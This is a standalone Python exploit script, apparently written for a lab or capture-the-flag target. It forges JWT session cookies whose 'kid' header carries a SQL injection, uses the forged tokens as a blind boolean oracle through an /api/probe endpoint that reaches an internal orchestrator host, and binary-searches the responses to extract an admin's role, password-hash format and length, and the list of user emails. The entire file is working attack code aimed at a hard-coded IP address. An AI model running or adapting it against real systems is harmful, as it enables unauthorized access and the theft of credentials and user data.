import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"; KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def oracle(cond, tries=5, sl=0.1):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    t=f"{h}.{p}.{sig}"
    for i in range(tries):
        req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
        try:
            with urllib.request.urlopen(req,timeout=25) as r:
                r.read(); time.sleep(sl); return True
        except urllib.error.HTTPError as e:
            e.read()
            if e.code==403: time.sleep(sl); return False
            time.sleep(0.6)
        except Exception: time.sleep(0.6)
    raise RuntimeError("oracle failed")
def intval(expr,lo=0,hi=1000):
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
E="admin@continuum.local"
print("role admin?", oracle(f"SELECT count(*) FROM users WHERE email='{E}' AND role='admin'"), flush=True)
print("role viewer?", oracle(f"SELECT count(*) FROM users WHERE email='{E}' AND role='viewer'"), flush=True)
print("role operator?", oracle(f"SELECT count(*) FROM users WHERE email='{E}' AND role='operator'"), flush=True)
print("pw like pbkdf2", oracle(f"SELECT count(*) FROM users WHERE email='{E}' AND password LIKE 'pbkdf2%'"), flush=True)
print("pw like $2", oracle(f"SELECT count(*) FROM users WHERE email='{E}' AND password LIKE '$2%'"), flush=True)
print("pw like sha", oracle(f"SELECT count(*) FROM users WHERE email='{E}' AND password LIKE '%:%'"), flush=True)
print("pw len", intval(f"SELECT length(password) FROM users WHERE email='{E}'",0,200), flush=True)
print("users @continuum.local count", intval(f"SELECT count(*) FROM users WHERE email LIKE '%@continuum.local'",0,100), flush=True)
print("concat len", intval(f"SELECT length(group_concat(email,'|')) FROM users WHERE email LIKE '%@continuum.local'",0,2000), flush=True)
